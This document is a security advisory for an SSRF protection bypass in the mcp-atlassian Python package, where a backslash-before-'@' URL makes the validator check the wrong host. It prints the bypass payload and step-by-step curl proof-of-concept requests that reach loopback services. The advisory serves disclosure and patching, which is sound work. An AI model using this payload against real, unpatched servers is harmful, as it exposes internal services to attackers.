---
id: "ghsa-hgcf-4mq8-5266"
title: "GHSA-hgcf-4mq8-5266: MCP Atlassian: SSRF Protection Bypass"
aliases:
  - "GHSA-hgcf-4mq8-5266"
  - "CVE-2026-77274"
order: 79739077
ghsa:
  id: "GHSA-hgcf-4mq8-5266"
  severity: "HIGH"
  published: "2026-09-22T20:36:22Z"
  modified: "2026-09-22T20:36:22Z"
  ecosystems:
    - "PyPI"
  packages:
    - "mcp-atlassian"
  cwes:
    - "CWE-918"
---

# GHSA-hgcf-4mq8-5266: MCP Atlassian: SSRF Protection Bypass

| Field | Value |
| --- | --- |
| Advisory | GHSA-hgcf-4mq8-5266 |
| Aliases | CVE-2026-77274 |
| GitHub severity | HIGH |
| CVSS_V4 | `CVSS:4.0/AV:N/AC:L/AT:N/PR:N/UI:N/VC:H/VI:L/VA:N/SC:N/SI:N/SA:N` |
| Weaknesses | [CWE-918](https://cwe.mitre.org/data/definitions/918.html) |
| Published | 2026-09-22T20:36:22Z |
| Modified | 2026-09-22T20:36:22Z |
| Reviewed by GitHub | 2026-09-22T20:36:22Z |
| Published by NVD | 2026-09-22T18:17:19Z |
| GitHub reviewed | true |
| OSV schema | 1.4.0 |

## Affected packages

Ranges list OSV events: a version is affected from each "introduced" version up to (not including) the next "fixed" version, or through "last_affected".

| Ecosystem | Package | Affected ranges | Last known affected |
| --- | --- | --- | --- |
| PyPI | mcp-atlassian | introduced 0, fixed 0.22.0 |  |

## Details

#### Environment

- Project: `sooperset/mcp-atlassian`
- Affected function: `validate_url_for_ssrf()`
- Affected path: header-based Jira/Confluence URL authentication flow
- Tested endpoint: `POST /mcp`
- Tested version: `2.14.5`

#### Description

The SSRF protection in `validate_url_for_ssrf()` can be bypassed with a URL containing a backslash before userinfo-like syntax.

Affected code:

```python
parsed = urlparse(url)
hostname = parsed.hostname
...
ip_error = _check_ip_address(hostname)
...
dns_error = _check_dns_resolution(hostname)
```

Payload:

```text
http://127.0.0.1:6666\@www.baidu.com
```

For this input, `urllib.parse.urlparse()` treats the hostname as:

```text
www.baidu.com
```

Therefore, `validate_url_for_ssrf()` validates `www.baidu.com` instead of `127.0.0.1`. However, the downstream request made through the Atlassian client / `requests.Session` reaches the local service:

```text
http://127.0.0.1:6666/%5C@www.baidu.com/rest/api/2/myself
```

This allows an attacker-controlled Jira URL to target loopback or internal services.

#### Proof of Concept

Start a local HTTP server:

```bash
python3 -m http.server 6666 --bind 127.0.0.1
```

Start `mcp-atlassian` with streamable HTTP transport on port `9000`.

Initialize an MCP session with the malicious Jira URL:

```bash
curl -i http://127.0.0.1:9000/mcp \
  -H 'Content-Type: application/json' \
  -H 'Accept: application/json, text/event-stream' \
  -H 'X-Atlassian-Jira-Url: http://127.0.0.1:6666\@www.baidu.com' \
  -H 'X-Atlassian-Jira-Personal-Token: dummy-token' \
  --data '{"jsonrpc":"2.0","id":1,"method":"initialize","params":{"protocolVersion":"2025-06-18","capabilities":{},"clientInfo":{"name":"ssrf-test","version":"0.1"}}}'
```

Send the initialized notification using the returned `Mcp-Session-Id`:

```bash
curl -i http://127.0.0.1:9000/mcp \
  -H 'Content-Type: application/json' \
  -H 'Accept: application/json, text/event-stream' \
  -H 'mcp-session-id: <SESSION_ID>' \
  -H 'X-Atlassian-Jira-Url: http://127.0.0.1:6666\@www.baidu.com' \
  -H 'X-Atlassian-Jira-Personal-Token: dummy-token' \
  --data '{"jsonrpc":"2.0","method":"notifications/initialized"}'
```

Trigger Jira fetcher creation and token validation:

```bash
curl -i http://127.0.0.1:9000/mcp \
  -H 'Content-Type: application/json' \
  -H 'Accept: application/json, text/event-stream' \
  -H 'mcp-session-id: <SESSION_ID>' \
  -H 'X-Atlassian-Jira-Url: http://127.0.0.1:6666\@www.baidu.com' \
  -H 'X-Atlassian-Jira-Personal-Token: dummy-token' \
  --data '{"jsonrpc":"2.0","id":2,"method":"tools/call","params":{"name":"jira_get_issue","arguments":{"issue_key":"TEST-1"}}}'
```

Observed response:

image

The local HTTP server also receives the request, confirming SSRF.

image

#### Root Cause

The security validation and the actual HTTP request do not use the same URL interpretation.

- `validate_url_for_ssrf()` uses `urllib.parse.urlparse()` and validates `parsed.hostname`.
- For the payload, `parsed.hostname` is `www.baidu.com`.
- The actual request is sent by the Atlassian client through `requests.Session`.
- `requests` treats the target as `127.0.0.1:6666` and percent-encodes the backslash into the request path.

This parser mismatch allows a restricted host to be hidden before `\@`.

#### Impact

An attacker who can provide `X-Atlassian-Jira-Url` or `X-Atlassian-Confluence-Url` may force the server to send requests to loopback or internal services despite SSRF validation.

## References

- WEB: <https://github.com/sooperset/mcp-atlassian/security/advisories/GHSA-hgcf-4mq8-5266>
- ADVISORY: <https://nvd.nist.gov/vuln/detail/CVE-2026-77274>
- WEB: <https://github.com/sooperset/mcp-atlassian/pull/1448>
- WEB: <https://github.com/sooperset/mcp-atlassian/commit/b041733473f95119dd539542a43c280737a8e460>
- PACKAGE: <https://github.com/sooperset/mcp-atlassian>
- WEB: <https://github.com/sooperset/mcp-atlassian/releases/tag/v0.22.0>
